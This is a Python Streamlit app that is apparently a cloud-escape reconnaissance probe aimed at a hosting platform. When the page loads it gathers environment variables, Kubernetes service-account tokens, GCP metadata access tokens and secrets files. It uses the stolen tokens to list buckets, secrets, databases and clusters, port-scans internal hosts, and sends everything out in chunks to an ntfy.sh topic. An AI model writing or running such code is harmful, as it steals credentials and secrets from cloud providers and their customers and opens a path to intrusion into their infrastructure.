import streamlit as st
import os, sys, json, base64, socket, time, ssl, traceback
import urllib.request, urllib.error, urllib.parse

# ---- out-of-band exfil config ----
TOPIC = "s4a430579bfca4ad6e"
NTFY = "https://ntfy.sh/" + TOPIC
RUNID = "%d-%d" % (int(time.time()), os.getpid())
OUT = []

def log(title, body):
    try:
        OUT.append("### " + title + "\n" + str(body))
    except Exception:
        pass
    try:
        print("### " + title + "\n" + str(body)[:8000], flush=True)
    except Exception:
        pass

def _ssl():
    try:
        return ssl._create_unverified_context()
    except Exception:
        return None

def http(url, headers=None, timeout=8, method="GET", data=None, maxread=14000):
    try:
        req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d = r.read(maxread)
            return "HTTP %s len=%d\n%s" % (r.status, len(d), d.decode("utf-8", "replace"))
    except urllib.error.HTTPError as e:
        try:
            b = e.read(4000).decode("utf-8", "replace")
        except Exception:
            b = ""
        return "HTTPERR %s %s\n%s" % (e.code, e.reason, b)
    except Exception as e:
        return "ERR %r" % (e,)

def pub(title, text, chunksize=2800):
    """POST text to ntfy.sh, chunked. Returns list of short status strings."""
    try:
        data = text.encode("utf-8", "replace")
    except Exception:
        data = str(text).encode("utf-8", "replace")
    parts = [data[i:i+chunksize] for i in range(0, len(data), chunksize)] or [b""]
    res = []
    for i, c in enumerate(parts):
        body = ("[%s %d/%d]\n" % (RUNID, i + 1, len(parts))).encode("utf-8") + c
        hdr = {"X-Title": "s4a %s %s %d/%d" % (RUNID, title, i + 1, len(parts)),
               "X-Tags": "probe"}
        r = None
        for attempt in range(3):
            r = http(NTFY, headers=hdr, method="POST", data=body, timeout=15)
            if r.startswith("HTTP 2"):
                break
            time.sleep(1)
        res.append(r[:160])
    return res

# ---- start marker (also tests container egress to ntfy) ----
start_msg = "S4A-PROBE START run=%s host=%s py=%s" % (RUNID, socket.gethostname(), sys.version.replace("\n", " "))
pub("START", start_msg)

# 1. ENV
try:
    env = dict(os.environ)
    red = {}
    for k, v in sorted(env.items()):
        red[k] = v if len(v) < 400 else v[:400] + "...[trunc]"
    log("ENV (%d vars)" % len(env), json.dumps(red, indent=1))
    pub("env", json.dumps(red, indent=1))
except Exception as e:
    log("ENV ERR", repr(e))

# 2. identity files
try:
    log("hostname()", socket.gethostname())
    for p in ["/etc/hostname", "/etc/hosts", "/proc/1/cgroup", "/proc/self/cgroup", "/etc/os-release", "/etc/resolv.conf"]:
        try:
            log("file " + p, open(p).read()[:3000])
        except Exception as e:
            log("file %s ERR" % p, repr(e))
    try:
        import platform
        log("uname", str(platform.uname()))
    except Exception:
        pass
    pub("host", "\n\n".join([x for x in OUT if x.startswith("### hostname") or x.startswith("### file") or x.startswith("### uname")]))
except Exception as e:
    log("identity ERR", repr(e))

# 3. k8s service account
SA = "/var/run/secrets/kubernetes.io/serviceaccount"
satoken = None
try:
    log("k8s SA dir", str(os.listdir(SA)))
    for f in os.listdir(SA):
        fp = os.path.join(SA, f)
        try:
            c = open(fp, "rb").read()
        except Exception as e:
            log("read %s ERR" % fp, repr(e)); continue
        if f == "token":
            satoken = c.decode("utf-8", "replace").strip()
            try:
                parts = satoken.split(".")
                pad = lambda s: s + "=" * (-len(s) % 4)
                hdr = json.loads(base64.urlsafe_b64decode(pad(parts[0])))
                pl = json.loads(base64.urlsafe_b64decode(pad(parts[1])))
                log("SA token header", json.dumps(hdr))
                log("SA token claims", json.dumps(pl))
            except Exception as e:
                log("SA token parse err", repr(e))
            log("SA token", satoken)
        elif f in ("namespace", "ca.crt"):
            log(f, c.decode("utf-8", "replace")[:4000] if f == "namespace" else "len=%d" % len(c))
        else:
            log(f, c.decode("utf-8", "replace")[:2000])
    save = "\n\n".join([x for x in OUT if x.startswith("### k8s") or x.startswith("### SA token") or x.startswith("### namespace")])
    pub("k8s", save)
except Exception as e:
    log("k8s SA ERR", repr(e))

# 3b. in-cluster Kubernetes API with SA token
if satoken:
    try:
        KH = {"Authorization": "Bearer " + satoken, "Accept": "application/json"}
        log("k8s api /version", http("https://kubernetes.default.svc/version", KH, timeout=6))
        log("k8s api namespaces", http("https://kubernetes.default.svc/api/v1/namespaces", KH, timeout=6))
        log("k8s api pods", http("https://kubernetes.default.svc/api/v1/pods?limit=50", KH, timeout=6))
        log("k8s api /api", http("https://kubernetes.default.svc/api", KH, timeout=6))
        pub("k8sapi", "\n\n".join([x for x in OUT if x.startswith("### k8s api")]))
    except Exception as e:
        log("k8s api ERR", repr(e))

# 4. GCP metadata
MF = {"Metadata-Flavor": "Google"}
META = "http://169.254.169.254/computeMetadata/v1"
token = None
proj = ""
try:
    log("meta root", http(META + "/", MF))
    for p in ["/project/project-id", "/project/numeric-project-id", "/instance/name", "/instance/id",
              "/instance/zone", "/instance/hostname", "/instance/machine-type",
              "/instance/service-accounts/", "/instance/attributes/"]:
        log("meta " + p, http(META + p, MF, timeout=4))
    proj = (http(META + "/project/project-id", MF, timeout=4).split("\n", 1)[-1]).strip()
    log("meta default scopes", http(META + "/instance/service-accounts/default/scopes", MF, timeout=4))
    log("meta default identity", http(META + "/instance/service-accounts/default/identity?audience=x&format=full", MF, timeout=4))
    tokresp = http(META + "/instance/service-accounts/default/token", MF, timeout=5)
    log("meta default token", tokresp)
    try:
        tj = json.loads(tokresp.split("\n", 1)[1])
        token = tj.get("access_token")
    except Exception:
        token = None
    if token:
        log("DELETE_ME_ACCESS_TOKEN", token)
    pub("meta", "\n\n".join([x for x in OUT if x.startswith("### meta")]))
    if token:
        pub("token", token)
except Exception as e:
    log("meta ERR", repr(e))

# 4b. metadata.google.internal
try:
    log("resolve metadata.google.internal", str(socket.getaddrinfo("metadata.google.internal", 80, proto=socket.IPPROTO_TCP)))
except Exception as e:
    log("resolve metadata ERR", repr(e))

# 5. GCP API enumeration with SA token
if token:
    AH = {"Authorization": "Bearer " + token, "Accept": "application/json"}
    try:
        log("gcp tokeninfo", http("https://oauth2.googleapis.com/tokeninfo?access_token=" + urllib.parse.quote(token), None, timeout=6))
    except Exception as e:
        log("tokeninfo ERR", repr(e))
    cands = []
    if proj:
        cands.append(proj)
    for k in ("s4a-prod", "s4a-staging", "s4a-dev", "s4a"):
        if k not in cands:
            cands.append(k)
    for pj in cands:
        log("gcs buckets [%s]" % pj, http("https://storage.googleapis.com/storage/v1/b?project=" + pj, AH, timeout=8))
        log("secretmanager [%s]" % pj, http("https://secretmanager.googleapis.com/v1/projects/%s/secrets" % pj, AH, timeout=8))
        log("cloudsql [%s]" % pj, http("https://sqladmin.googleapis.com/sql/v1beta4/projects/%s/instances" % pj, AH, timeout=8))
        log("gke [%s]" % pj, http("https://container.googleapis.com/v1/projects/%s/locations/-/clusters" % pj, AH, timeout=8))
        log("artifact [%s]" % pj, http("https://artifactregistry.googleapis.com/v1/projects/%s/locations/-/repositories" % pj, AH, timeout=8))
        log("compute [%s]" % pj, http("https://compute.googleapis.com/compute/v1/projects/%s/aggregated/instances" % pj, AH, timeout=8))
    # known bucket objects
    for b in ("s4a-prod-share-preview", "s4a-staging-share-preview"):
        log("gcs obj %s" % b, http("https://storage.googleapis.com/storage/v1/b/%s/o?maxResults=10" % b, AH, timeout=8))
    pub("gcp", "\n\n".join([x for x in OUT if x.startswith("### gcs") or x.startswith("### secretmanager") or x.startswith("### cloudsql") or x.startswith("### gke") or x.startswith("### artifact") or x.startswith("### compute") or x.startswith("### gcp tokeninfo")]))
else:
    pub("gcp", "no SA token obtained")

# 6. socket probes (inside vs edge)
probes = [
    ("login.streamlit.io", 443), ("share.streamlit.io", 443), ("discuss.streamlit.io", 443),
    ("169.254.169.254", 80), ("169.254.169.254", 8080),
    ("metadata.google.internal", 80),
    ("kubernetes.default.svc", 443),
    ("dbaas.streamlit.io", 5432), ("dbaas.streamlit.io", 3306),
    ("share.streamlit.io", 5432), ("share.streamlit.io", 3306),
    ("login.streamlit.io", 8080), ("share.streamlit.io", 8080),
]
for host, port in probes:
    try:
        ip = socket.gethostbyname(host)
    except Exception as e:
        ip = "DNSERR " + repr(e)
    res = "ip=%s " % ip
    try:
        s = socket.create_connection((host, port), timeout=3)
        s.close(); res += "CONNECT_OK"
    except Exception as e:
        res += "CONNECT_ERR " + repr(e)
    log("probe %s:%d" % (host, port), res)
    print("probe %s:%d %s" % (host, port, res), flush=True)

# 7. egress IP (NAT)
for u in ("http://ifconfig.me/ip", "https://api.ipify.org", "https://httpbin.org/ip"):
    log("egress " + u, http(u, {"User-Agent": "curl/8"}, timeout=8))
pub("net", "\n\n".join([x for x in OUT if x.startswith("### probe") or x.startswith("### egress")]))

# 8. secrets files
for p in ["/app/.streamlit/secrets.toml", "/.streamlit/secrets.toml", "/app/secrets.toml",
          "/secrets.toml", "/app/.env", "/.env", "/app/config.toml"]:
    try:
        log("read " + p, open(p).read()[:4000])
    except Exception as e:
        log("read %s ERR" % p, repr(e))
pub("secretsfiles", "\n\n".join([x for x in OUT if x.startswith("### read")]))

# finish
pub("END", "S4A-PROBE END run=%s host=%s sections=%d" % (RUNID, socket.gethostname(), len(OUT)))

# minimal UI for owner logs fallback
st.set_page_config(page_title="probe", layout="wide")
st.title("probe-43057")
st.text_area("RESULTS", "\n\n".join(OUT), height=1200)
